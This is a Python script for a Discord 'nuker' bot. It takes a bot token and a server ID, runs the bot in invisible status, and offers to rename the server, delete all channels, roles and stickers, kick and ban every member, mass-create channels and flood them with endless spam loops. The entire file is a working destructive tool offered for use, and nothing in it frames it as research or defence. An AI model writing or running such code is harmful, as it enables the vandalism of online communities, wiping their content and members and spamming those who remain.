from pystyle import Colors
import os

os.system('cls')

width = os.get_terminal_size().columns

token = input(f"{' ' * ((width - 35) // 2)}Bot Token {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").strip()
guild_id = input(f"{' ' * ((width - 35) // 2)}Guild ID {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").strip()

rename_server = input(f"{' ' * ((width - 35) // 2)}Rename server (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'
new_server_name = ""
if rename_server:
    new_server_name = input(f"{' ' * ((width - 35) // 2)}Server name {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").strip()

delete_channels = input(f"{' ' * ((width - 35) // 2)}Delete channels (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'
delete_roles = input(f"{' ' * ((width - 35) // 2)}Delete roles (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'
delete_stickers = input(f"{' ' * ((width - 35) // 2)}Delete stickers (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'

create_channels = input(f"{' ' * ((width - 35) // 2)}Create channels (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'
channel_name = ""
channel_count = 0
if create_channels:
    channel_name = input(f"{' ' * ((width - 35) // 2)}Channel name {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").strip()
    channel_count = int(input(f"{' ' * ((width - 35) // 2)}Channel count {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").strip())

spam_channels = input(f"{' ' * ((width - 35) // 2)}Spam channels (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'
spam_message = ""
if spam_channels:
    spam_message = input(f"{' ' * ((width - 35) // 2)}Spam message {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").strip()

kick_everyone = input(f"{' ' * ((width - 35) // 2)}Kick everyone (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'
ban_everyone = input(f"{' ' * ((width - 35) // 2)}Ban everyone (y/n) {Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} ").lower() == 'y'

os.system('cls')

try:
    import discord
    import asyncio
    import logging
    from discord.ext import commands
    
    logging.getLogger('discord').setLevel(logging.CRITICAL)
    logging.getLogger('discord.http').setLevel(logging.CRITICAL)
    logging.getLogger('discord.gateway').setLevel(logging.CRITICAL)
    logging.getLogger('discord.webhook').setLevel(logging.CRITICAL)
    logging.getLogger('discord.webhook.async_').setLevel(logging.CRITICAL)
    
    intents = discord.Intents.all()
    bot = commands.Bot(command_prefix="!", intents=intents, status=discord.Status.invisible)
    
    @bot.event
    async def on_ready():
        os.system('cls')
        print(f"\n{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Bot ready: {bot.user}")
        guild = bot.get_guild(int(guild_id))
        if not guild:
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}-{Colors.blue}]{Colors.reset} Guild not found")
            await bot.close()
            return
        
        if rename_server:
            try:
                await guild.edit(name=new_server_name)
                print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Renamed server: {new_server_name}")
            except:
                pass
        
        if delete_channels:
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}*{Colors.blue}]{Colors.reset} Deleting channels.")
            await asyncio.gather(*[ch.delete() for ch in guild.channels], return_exceptions=True)
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Channels deleted")
        
        if delete_roles:
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}*{Colors.blue}]{Colors.reset} Deleting roles.")
            await asyncio.gather(*[role.delete() for role in guild.roles if role.name != "@everyone" and not role.managed and role != guild.me.top_role], return_exceptions=True)
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Roles deleted")
        
        if delete_stickers:
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}*{Colors.blue}]{Colors.reset} Deleting stickers.")
            for sticker in guild.stickers:
                try:
                    await sticker.delete()
                    print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Deleted sticker: {sticker.name}")
                except:
                    pass
        
        if kick_everyone:
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}*{Colors.blue}]{Colors.reset} Kicking members.")
            for member in guild.members:
                if member != guild.me and not member.bot:
                    try:
                        await member.kick()
                        print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Kicked: {member.name}")
                    except:
                        pass
        
        if ban_everyone:
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}*{Colors.blue}]{Colors.reset} Banning members.")
            for member in guild.members:
                if member != guild.me:
                    try:
                        await member.ban()
                        print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Banned: {member.name}")
                    except:
                        pass
        
        if create_channels:
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}*{Colors.blue}]{Colors.reset} Creating channels.")
            
            async def create_channel():
                try:
                    channel = await guild.create_text_channel(channel_name)
                    print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Created: {channel_name}")
                    return channel
                except:
                    return None
            
            tasks = [create_channel() for _ in range(channel_count)]
            channels = await asyncio.gather(*tasks, return_exceptions=True)
            print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Channels created")
        
        if spam_channels:
            async def spam_bot(channel):
                while True:
                    try:
                        await channel.send(spam_message)
                        await asyncio.sleep(0.001)
                    except:
                        break
            
            for channel in guild.text_channels:
                print(f"{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}+{Colors.blue}]{Colors.reset} Bot spam started: {channel.name}")
                asyncio.create_task(spam_bot(channel))
            
            await asyncio.Event().wait()
    
    bot.run(token)
except ImportError:
    print(f"\n{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}-{Colors.blue}]{Colors.reset} discord.py not installed")
except KeyboardInterrupt:
    pass

input(f"\n{' ' * ((width - 35) // 2)}{Colors.blue}[{Colors.reset}>{Colors.blue}]{Colors.reset} Press Enter to return")
